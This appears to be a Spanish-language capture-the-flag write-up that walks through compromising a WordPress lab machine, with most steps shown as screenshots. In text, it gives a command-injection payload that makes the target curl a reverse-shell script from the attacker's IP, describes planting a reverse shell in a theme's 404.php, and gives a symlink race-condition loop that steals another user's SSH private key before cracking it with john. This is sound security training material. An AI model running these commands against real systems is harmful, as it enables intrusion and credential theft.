#wordpress #wpscan #plugin 

-------------

![[Pasted image 20260731160033.png]]
# Fase de reconocimiento

![[Pasted image 20251205163247.png]]
![[Pasted image 20251209152726.png]]

###### Usando wpscan encontramos informacion interesante
![[Pasted image 20251205171001.png]]
![[Pasted image 20251205171028.png]]

###### Enumeramos usuarios validos con **wpscan**

![[Pasted image 20251205215031.png]]

![[Pasted image 20251205215049.png]]
![[Pasted image 20251205215152.png]]
![[Pasted image 20251205215212.png]]

****

###### Despues de iniciar sesion en el dashboard de wordpress y ver que no podemos hacer nada vamos a intentar realizar un escaneo pero proporcionando un **api token** para poder ver mas informacion:
**el token que nos descargamos nos permite acceder a toda la base de datos de wpscan donde se encuentran todas las vulnerabilidades, por eso nos da mas informacion en este segundo escaneo**
![[Pasted image 20251209155657.png]]
![[Pasted image 20251209155728.png]]
![[Pasted image 20251209155745.png]]
![[Pasted image 20251209155800.png]]
**Centrandonos en la primera vulnerabilidad encontramos que podemos anadir un campo wpda_role=administrator para conseguir privilegios**
![[Pasted image 20251209165113.png]]
![[Pasted image 20251209165128.png]]
###### Y ahora podemos ver muchas mas opciones en nuestro dashboard de wordpress

###### Las vulnerabilidades en wordpress sobretodo son por plugins maliciosos, en este caso lo es al menos, vamos buscando en la pestana **tools/herramientas** y dentro de la misma buscamos **editor theme/editor de temas** ya que aqui encontraremos los archivos en formato codigo y podremos encontrar alguno que podamos manipular. Primero probamos con el plugin que nos dio acceso al sistema pero no hay suerte, buscando entre los demas plugins encontramos un archivo llamado **twenty twenty one 404 template 404.php** siendo php podemos mandarnos una reverse shell
![[Pasted image 20251210142555.png]]
![[Pasted image 20251210144225.png]]
###### Desde otra pestana nos dirigimos a la direccion donde se encuentra nuestro script http://10.81.144.149/wordpress/wp-content/themes/twentytwentyone/404.php siempre en la carpeta **wp-content/themes/nombreplugin/archivocontaminado**
![[Pasted image 20251210144406.png]]

###### Navegando por los archivos de configuracion encontramos lo siguiente 
![[Pasted image 20251210150030.png]]
#puertosinternos #puertos #internos #escaneo
###### Investigando los procesos internos y conexiones internas podemos ver que hay un puerto 9999 abierto que solo se puede ver de forma interna.
![[Pasted image 20251210163622.png]]

###### Para recabar mas informacion lo que haremos es usar las herramientas **linpeas.sh** **pspy64**
![[Pasted image 20251210164435.png]]

###### Despues de toda la enumeracion no encontramos nada mas jugoso que el **puerto 9999** por tanto vamos a atacar ese vector, usaremos la siguiente herramienta
<mark style="background: #FFF3A3A6;">https://github.com/nicocha30/ligolo-ng</mark>
###### Nos ayudara a pivotar entre maquinas y crearnos un tunel con el que poder conectarnos a ese puerto
**La sintaxis para trabajar con la herramienta es la siguiente:**
![[Pasted image 20251210165730.png]]
- ##### 1 -> Creamos el usuario nsix y la red ligolo
- ##### 2 -> Activamo la red ligolo
- ##### 3 -> Anadimos un punto de referencia ficticio que es la ip **240.0.0.1**
- ###### Nos descargamos el **proxy** y **agent** para hacer el tunel entre las maquinas. 
<mark style="background: #FFF3A3A6;">https://github.com/nicocha30/ligolo-ng/releases/tag/v0.7.2-alpha</mark>
![[Pasted image 20251210170446.png]]
###### A continuacion subimos el **agent** a la maquina victima.
![[Pasted image 20251210170608.png]]
###### Procedemos a la conexion: 
![[Pasted image 20251210170848.png]]
**Puerto 11601 porque es por el que escucha por defecto ligolo, lo marca en la pestana info encima del banner**
![[Pasted image 20251210171156.png]]
###### En este punto la conexion es completa, importante **session** para escoger la sesion que queremos iniciar aunque en este caso sea una unica y **start** para comenzar 

#### Como ahora es como si nuestra maquina local fuera la victima podemos simplemente entrar en el navegador y buscar el servicio en cuestion
![[Pasted image 20251210171537.png]]

###### Probamos con caracteres especiales y el unico campo que no satinitiza del todo bien es el campo **check user** por tanto atacaremos ese vector en un inicio.
```
|curl${IFS}http://192.168.129.242/payload.sh
```

![[Pasted image 20251210172549.png]]
###### Capturamos la peticion con burp y vamos a trabajar con ella
![[Pasted image 20251210172640.png]]
![[Pasted image 20251210172806.png]]
###### Recibimos la peticion desde burp **nota como al principio no nos llegaba la peticion porque estabamos escuchado en el puerto 4444 y cuando no se nos permite especificar el puerto este siempre sera el 80**
###### Ahora que sabemos que desde la web nos realiza la peticion a nuetro script con la reverse shell lo que vamos a hacer es ponernos en escucha en el puerto **4443** ya que es ahi donde el script manda la shell 
**Desglosamos las 4 ventanas**
- ##### 1 -> Maquina victima con el **agent** subido y ejecutado para que en la segunda ventana en nuestra maquina recibir la conexion y crear el puente.
- ##### 2 -> Nuestra maquina, herramienta **ligolo** que crea **puentes** entre nuestra maquina y la maquina victima para poder ver **puertos** que solo podria ver la maquina victima
- ##### 3 -> Es donde estabamos en escucha para que desde la web enviar la peticion http al script que hay en nuestra maquina con la reverse shell
- ##### 4 -> Estamos en escucha con **rlwrap** y obtenemos la reverse shell
![[Pasted image 20251211151724.png]]

###### Haciendo busqueda de binarios encontramos un binario que podemos explotar en nombre de **youcef**
![[Pasted image 20251212195718.png]]
###### Con el binario podemos leer algunos archivos pero tiene restricciones por lo que no nos sirve de mucho por ahora.
#racecondition #race #racecondition 

**Vamos a explotar una race condition**:

###### El script que vamos a usar para la **race condition** es el siguiente 
```
while true; do 
    ln -sf /home/youcef/.ssh/id_rsa flip; 
    rm flip; 
    touch flip; 
done &
```

**Desglose:**
- ##### ln -sf file flip -> Hace que **flip** sea un symlink hacia la **id_rsa** de youcef que es lo que queremos leer.
- ##### rm flip -> Borra el archivo flip.
- ##### touch flip -> Crea un archivo llamado flip.
###### La vulnerabilidad trata de crear un link simbolico que si nos pertenece e intentar leerlo, a veces en el bucle sera el nuestro y podremos leerlo y otras simplemente no porque no tenemos permisos. **En la parte superior el script esta completo pero la metodologia de ataque es la siguiente,** la primera parte del script se encarga de crear dicho enlace simbolico 
```
while true; do ln -sf /home/youcef/.ssh/id_rsa flip; rm flip; touch flip; done &
```
###### Eso de manera infinita creara enlaces simbolicos llamados flip, los borrara y volvera a crear, de manera que con el siguiente script leeremos ese microsegundo donde el enlace simbolico funciona y por tanto nos permite leer el contenido
```
for i in {1..20}; do /home/youcef/./readfile flip; done
```

###### En la siguiente imagen se ve como cada vez que hago **ls -la** aparece en unas ocasiones **flip** y en otras **flip -> /home/youcef/.ssh/id_rsa**, el **for** de arriba se encarga de leernos flip para que nos devuelva el error cuando no seamos propietarios y la **id_rsa** cuando lo seamos.###### Todo esto es posible porque **el binario de youcef lee archivos**
![[Pasted image 20251212202335.png]]

###### Usamos el segundo script y vemos como en el  primer intento no me devuelve nada porque en los 20 intentos del for ninguno fuimos propietarios pero en el segundo intento:
![[Pasted image 20251212202447.png]]
![[Pasted image 20251212202511.png]]
#ssh2john #john #crack #crackpassword #password #id_rsa 
###### Copiamos la clave id_rsa y le damos permisos en nuestro equipo. Tambien vamos a usar **ssh2john** para crear un hash que poder crackear con **john** ya que al iniciar sesion con la clave rsa igualmente nos pide contrasena.
![[Pasted image 20251212203652.png]]
![[Pasted image 20251212203920.png]]
## Otra forma de crackear
#### nota el --wordlist=/
![[Pasted image 20260119165708.png]]
# IMPORTANTE. 
#### La clave id_rsa al principio me ha dado muchos problemas, lo que he hecho ha sido copiar por partes, es decir, primer la linea superior, bloque central y frase final asi evitando que haya espacios o saltos de lineas.
![[Pasted image 20251212213449.png]]